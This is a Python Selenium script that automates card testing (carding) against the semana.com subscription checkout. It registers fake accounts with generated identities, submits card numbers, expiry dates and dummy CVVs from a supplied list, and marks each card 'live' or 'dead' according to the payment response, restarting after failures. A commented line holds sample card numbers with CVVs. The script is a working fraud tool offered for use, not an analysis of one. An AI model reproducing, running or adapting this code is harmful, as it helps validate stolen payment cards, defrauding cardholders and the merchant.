import selenium
import random
import string
import time
from selenium import webdriver
from selenium.webdriver.common.action_chains import ActionChains
from selenium.webdriver import ActionChains
from selenium.webdriver.support.select import Select
from selenium.webdriver.common.keys import Keys
from selenium.common.exceptions import NoSuchElementException
from random import seed
from faker import Faker
from random import randint
from time import sleep
from captche import estadocc
from captche import updatecc
import sys, json, time

global data
num=0
cont=0

fake = Faker(['en-US', 'en_US', 'en_US', 'en-US'])
first_name=fake.first_name()
last_name=fake.last_name()
city=fake.city()
street_address=fake.street_address()
state=fake.state()
zipcode=fake.zipcode()
phone_number=fake.phone_number()
correo=fake.email()

def iselementpresent_css(driver,by):
    try:
        sleep(1)
        driver.find_element_by_css_selector(by);
        return True
    except NoSuchElementException:
        return False

def iselementpresent_id(driver,by):
    try:
        sleep(1)
        driver.find_element_by_id(by)
        return True
    except NoSuchElementException:
        return False

def elementdisplayed(driver,elemet):
    if driver.find_element_by_xpath(elemet).is_displayed():
        return True
    else:
        return False
def elementdisplayed_id(driver,elemet):
    if driver.find_element_by_id(elemet).is_displayed():
        return True
    else:
        return False
def elementdisplayed_css(driver,elemet):
    if driver.find_element_by_css_selector(elemet).is_displayed():
        return True
    else:
        return False

def click_xpath(driver,elemet):
    driver.find_element_by_xpath(elemet).click()
def click_id(driver,elemet):
    driver.find_element_by_id(elemet).click()

def submit_xpath(driver,elemet):
    driver.find_element_by_xpath(elemet).submit()

def send_keys_xpath(driver,elemt,keys):
    driver.find_element_by_xpath(elemt).send_keys(keys)

def send_keys_ccs(driver,elemt,keys):
    driver.find_element_by_css_selector(elemt).send_keys(keys)

def send_keys_id(driver,elemt,keys):
    driver.find_element_by_id(elemt).send_keys(keys)

def get_random_string(length):
    letters = string.ascii_lowercase
    result_str = ''.join(random.choice(letters) for i in range(length))
    return result_str

def randomnumber(inicio,fin):
    
    for _ in range(fin):
        value = randint(inicio, fin)
        return value

def iselementpresent(driver,by):
    try:
        sleep(1)
        driver.find_element_by_xpath(by)
        return True
    except NoSuchElementException:
        return False


def tiempoelemento(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        if tiempo<=30:
            if iselementpresent(driver,by):
                if driver.find_element_by_xpath(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False

def tiempoelemento_css(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        if tiempo<=30:
            if iselementpresent_css(driver,by):
                if driver.find_element_by_css_selector(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False

def tiempoelemento_id(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        if tiempo<=30:
            if iselementpresent_id(driver,by):
                if driver.find_element_by_id(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False

def restart(driver):
     global cont
     global correo
     correo=fake.email()
     cont=1
     driver.close()
     driver.quit()
     sleep(1)
     load()

def sum():
    global num
    global cont
    num+=1
    cont+=1

    

def load():
    #print("inicio")

    contcc=0
    while contcc==0:
        resp=estadocc(data[num])
        if(resp==False):
            sumNum()
        else:
            contcc=1

    if num>=len(data):
        sys.exit(1)

    options = webdriver.ChromeOptions()
    options.add_argument("--window-size=1920,1080")
    options.add_argument("--blink-settings=imagesEnabled=false")
    options.add_argument("--incognito")
    options.add_argument("--disable-gpu")
    #options.add_argument("--headless")
    options.add_argument("--disable-infobars")
    options.add_argument("--no-sandbox")
    options.add_argument("--disable-dev-shm-usage")
    #options.set_headless()
    driver = webdriver.Chrome(options=options)
    driver.get("https://www.semana.com/store/?utm_campaign=SuscripcionPortales&utm_medium=referral&utm_source=semana.com&utm_content=botonheader_ARC&utm_term=")
    sleep(6)
   
    clave=get_random_string(10)

    try:
        if(tiempoelemento(driver,"//*[@id='fusion-app']/div/main/div/div[1]/div[3]/div/div[1]/div[1]/div[3]/div/a")):
            click_xpath(driver,"//*[@id='fusion-app']/div/main/div/div[1]/div[3]/div/div[1]/div[1]/div[3]/div/a")
            sleep(2)
            if(tiempoelemento(driver,"//*[@id='contenedorModal']/input[1]")):
                send_keys_xpath(driver,"//*[@id='contenedorModal']/input[1]",first_name+" "+last_name)
                sleep(0.2)
                send_keys_xpath(driver,"//*[@id='contenedorModal']/input[2]",correo)
                sleep(0.2)
                send_keys_xpath(driver,"//*[@id='contenedorModal']/div[1]/input",clave)
                sleep(0.2)
                click_xpath(driver,"//*[@id='contenedorModal']/button")
                sleep(2)
                if(tiempoelemento(driver,"//*[@id='contenedorModal']/button[1]")):
                    click_xpath(driver,"//*[@id='contenedorModal']/button[1]")
                    sleep(2)
                    if(tiempoelemento(driver,"//*[@id='fusion-app']/div/main/div/div[2]/div[3]/div[1]/div[1]/div/div/div[1]/div[2]/div/input")):
                        send_keys_xpath(driver,"//*[@id='fusion-app']/div/main/div/div[2]/div[3]/div[1]/div[1]/div/div/div[1]/div[2]/div/input","318770"+str(randomnumber(1111,9999)))
                        sleep(1)
                        click_xpath(driver,"//*[@id='gtmInformacionStore']")
                        
                        sleep(2)
                        if(tiempoelemento(driver,"//*[@id='fusion-app']/div/main/div/div[2]/div[3]/div[1]/div[1]/div/div/div[1]/div[1]/div/input")):
                            pagar(driver)
                        else:
                            restart(driver)
                    else:
                            restart(driver)
                    if(tiempoelemento(driver,"//*[@id='fusion-app']/div/main/div/div[2]/div[3]/div[1]/div[1]/div/div/div[1]/div[1]/div/input")):
                        pagar(driver)
                    #driver.switch_to.window(driver.window_handles[1])
                    sleep(1)
                    # if(tiempoelemento(driver,"//*[@id='fusion-app']/div/main/div/div[1]/div[3]/div/div[1]/div[1]/div[3]/div/a")):
                    #     click_xpath(driver,"//*[@id='fusion-app']/div/main/div/div[1]/div[3]/div/div[1]/div[1]/div[3]/div/a")
                    #     sleep(2)
                        
                    # else:
                    #     restart(driver)
                else:
                    restart(driver)
            else:
                restart(driver)

        else:
            restart(driver)
    except Exception as ex:
        #print(str(ex))
        restart(driver)


def sumNum():
    global num
    num+=1

def pagar(driver):
    try:
       #print("pagaaaar")
       contcc=0
       while contcc==0:
           resp=estadocc(data[num])
           if(resp==False):
               sumNum()
           else:
               contcc=1
       if(num>=len(data)):
           sys.exit(1)
       if num<len(data):
           if cont<3:
               datos = data[num].split('|');
               cc=datos[0]
               mes=datos[1]
               anio=datos[2]
               ccv=datos[3]

               send_keys_xpath(driver,"//*[@id='fusion-app']/div/main/div/div[2]/div[3]/div[1]/div[1]/div/div/div[1]/div[1]/div/input",first_name+" "+last_name)
               sleep(0.2)
               send_keys_xpath(driver,"//*[@id='fusion-app']/div/main/div/div[2]/div[3]/div[1]/div[1]/div/div/div[2]/div[1]/div/input",cc)
               sleep(0.2)
               
               if len(ccv)==3:
                   send_keys_xpath(driver,"//*[@id='fusion-app']/div/main/div/div[2]/div[3]/div[1]/div[1]/div/div/div[2]/div[2]/div/input",'000')
               if len(ccv)==4:
                   send_keys_xpath(driver,"//*[@id='fusion-app']/div/main/div/div[2]/div[3]/div[1]/div[1]/div/div/div[2]/div[2]/div/input",'0000')
               sleep(0.2)
               Select(driver.find_element_by_name("mesVencimiento")).select_by_value(mes)
               sleep(0.2)
               Select(driver.find_element_by_name("anoVencimiento")).select_by_value(anio)
               sleep(0.2)
               send_keys_xpath(driver,"//*[@id='documento']","62524888")
               sleep(0.20)
               click_xpath(driver,"//*[@id='payDataPay']")
               sleep(3)

               
               if confirmar(driver):
                   updatecc(data[num],"live")
                   print("live "+str(data[num]))
                   sum()
                   restart(driver);
               else:
                   updatecc(data[num],"dead")
                   print("dead "+str(data[num]))
                   sum()
                   pagar(driver)
                   
                   
           else:
               restart(driver)
       else:
           sys.exit(1)

    except Exception as ex:
        print(str(ex))
        restart(driver)


def confirmar(driver):
    estado = "";
    resp = False;
    tiempo = 0;

    while estado=="":
        if tiempo<30:
            if iselementpresent(driver,"/html/body/div[1]/div/main/div/div[2]/div[3]/div[1]/div[1]/div/div/div[7]/div/div/div/label"):
                if elementdisplayed(driver,"/html/body/div[1]/div/main/div/div[2]/div[3]/div[1]/div[1]/div/div/div[7]/div/div/div/label"):
                    if driver.find_element_by_xpath("/html/body/div[1]/div/main/div/div[2]/div[3]/div[1]/div[1]/div/div/div[7]/div/div/div/label").text != "" :
                        estado = "dead"
            if iselementpresent(driver,"//*[@id='exitosoStore']/div[2]/h2"):
                if elementdisplayed(driver,"//*[@id='exitosoStore']/div[2]/h2"):
                    if driver.find_element_by_xpath("//*[@id='exitosoStore']/div[2]/h2").text != "" :
                        estado = "live"  
            if iselementpresent(driver,"//*[@id='gtmExitosoStore']/div[2]/h2"):
                if elementdisplayed(driver,"//*[@id='gtmExitosoStore']/div[2]/h2"):
                    if driver.find_element_by_xpath("//*[@id='gtmExitosoStore']/div[2]/h2").text != "" :
                        estado = "live"  
        else:
            estado = "error";
        tiempo=tiempo+1

    if estado=="dead":
        sleep(1)
        driver.refresh()
        sleep(0.2)
        driver.refresh()
        sleep(0.2)
        if(tiempoelemento(driver,"//*[@id='fusion-app']/div/main/div/div[2]/div[3]/div[1]/div[1]/div/div/div[1]/div[2]/div/input")):
            send_keys_xpath(driver,"//*[@id='fusion-app']/div/main/div/div[2]/div[3]/div[1]/div[1]/div/div/div[1]/div[2]/div/input","318770"+str(randomnumber(1111,9999)))
            sleep(1)
            click_xpath(driver,"//*[@id='gtmInformacionStore']")
            sleep(2)
            if(tiempoelemento(driver,"//*[@id='fusion-app']/div/main/div/div[2]/div[3]/div[1]/div[1]/div/div/div[1]/div[1]/div/input")):
                return False
            else:
                restart(driver)
                return False
        else:
            restart(driver)
            return False
        
       
       

    if estado=="live":
        return True

    if estado=="error":
        restart(driver)
        return False



try:
    data = (sys.argv[1])
    #data="[ 4915110166560303|12|2023|943 , 5523140001001057|01|2024|644 , 5111380100767442|06|2022|502 ]"
   
except:
    print ('ERROR')
    sys.exit(1)
data= (data.replace("[",""))
data= (data.replace("]",""))
data= (data.replace(" ",""))

data=data.split(",")
# for a in range(0,len(data)):
#     print(data[a])

load()









